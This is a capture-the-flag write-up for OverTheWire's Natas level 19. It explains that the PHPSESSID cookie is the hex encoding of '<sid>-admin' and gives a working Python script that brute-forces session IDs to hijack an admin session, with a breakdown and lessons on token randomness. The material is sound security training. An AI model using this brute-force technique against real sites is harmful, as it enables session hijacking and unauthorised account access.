# Natas 19 → Level 20

## Level Task
Find the Natas 20 password — same admin-session concept as the previous level, but the session ID is no longer sequential.

## My Understanding
The source code is functionally the same as Natas 18, but instead of a plain incrementing integer, the `PHPSESSID` is the ASCII-hex encoding of the string `"<sid>-admin"`. Since the encoding scheme is deterministic and known, we can still enumerate all possible underlying `sid` values, hex-encode each candidate string the same way the server does, and brute-force through them.

## Solution
```python
import requests

url = "http://natas19.natas.labs.overthewire.org/index.php"
auth = ("natas19", "[CURRENT-LEVEL_PASSWORD]")
log_file = "natas19_responses.log"

with requests.Session() as session, open(log_file, "w", encoding="utf-8") as out:
    baseline_hex = "203-admin".encode("ascii").hex()
    baseline = session.get(
        url, cookies={"PHPSESSID": baseline_hex}, auth=auth, timeout=10
    ).text
    out.write(f"=== BASELINE ({baseline_hex}) len={len(baseline)} ===\n{baseline}\n\n")

    for sid in range(1, 641):
        hex_sid = f"{sid}-admin".encode("ascii").hex()
        resp = session.get(
            url, cookies={"PHPSESSID": hex_sid}, auth=auth, timeout=10
        )

        out.write(
            f"=== sid={sid} PHPSESSID={hex_sid} status={resp.status_code} len={len(resp.text)} ===\n"
        )
        out.write(resp.text + "\n\n")

        if resp.text != baseline:
            print(f"[+] Diff logged at sid={sid} ({hex_sid}), len={len(resp.text)}")
```

## Command Breakdown
- `url`, `auth`, `log_file` — target endpoint, credentials, and the file used to record every response for later review.
- `with requests.Session() as session, open(log_file, "w", ...) as out:` — opens one HTTP session and one log file together for the whole run.
- `baseline_hex = "203-admin".encode("ascii").hex()` — builds a baseline session ID string using the server's known format and hex-encodes it exactly as the server would.
- `baseline = session.get(...).text` — captures the "normal" (non-admin) page response for comparison.
- `for sid in range(1, 641):` — iterates through plausible numeric session IDs.
- `hex_sid = f"{sid}-admin".encode("ascii").hex()` — recreates the server's exact encoding scheme for each candidate `sid`.
- `resp = session.get(url, cookies={"PHPSESSID": hex_sid}, auth=auth, timeout=10)` — sends the request using the crafted session ID.
- `out.write(...)` — logs full request/response details to disk for every attempt, since the "admin" marker text might not be known ahead of time.
- `if resp.text != baseline:` — flags responses that differ from the normal baseline for manual/automated review.
- `print(...)` — reports which `sid` produced a different response for quick visibility.

## Key Takeaways
- Obscuring a value's format (e.g., hex-encoding) is not the same as making it unguessable — if the encoding scheme is known or discoverable, brute-forcing is still straightforward.
- Logging full responses to a file is useful when you don't yet know the exact success string to search for.
- Session tokens must rely on cryptographic randomness, not predictable string patterns, however they're encoded.